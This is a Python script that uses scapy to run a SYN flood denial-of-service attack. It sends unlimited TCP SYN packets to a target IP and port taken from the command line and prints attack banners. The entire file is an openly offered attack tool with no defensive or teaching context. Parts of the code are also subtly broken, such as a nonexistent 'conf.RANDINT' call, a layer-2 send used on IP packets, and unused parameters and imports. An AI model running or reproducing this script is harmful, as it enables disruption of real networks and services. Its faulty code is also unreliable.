#!/usr/bin/env python3
from scapy.all import IP, TCP, sendp, conf
import argparse
import signal
import sys
import time

def syn_flood(target_ip, port=80, count_per_second=None):
    """Send SYN flood packets to target"""
    
    # Scapy optimization for raw socket performance
    conf.verb = 0
    
    print(f"[+] Starting SYN Flood Attack")
    print(f"    Target: {target_ip}:{port}")
    print(f"    Source IP: {get_source_ip()}")
    
    try:
        while True:
            # Craft SYN packet (SYN flag set, no ACK)
            pkt = IP(src=get_source_ip(), dst=target_ip) / \
                  TCP(sport=conf.RANDINT % 49152, dport=port, flags="S")
            
            sendp(pkt, verbose=False)
    except KeyboardInterrupt:
        print("\n[!] SYN Flood stopped by user.")

def get_source_ip():
    """Get local IP address"""
    try:
        import socket
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception as e:
        print(f"[-] Could not get source IP: {e}")
        return "127.0.0.1"

def main():
    parser = argparse.ArgumentParser(description="SYN")
    parser.add_argument("-t", "--target", required=True, help="Target IP address")
    parser.add_argument("-p", "--port", type=int, default=80, help="Target port (default: 80)")
    
    args = parser.parse_args()
    
    print("[*] SYN Flood Attack")
    print(f"[+] Target: {args.target}:{args.port}")
    
    syn_flood(args.target, args.port)

if __name__ == "__main__":
    main()
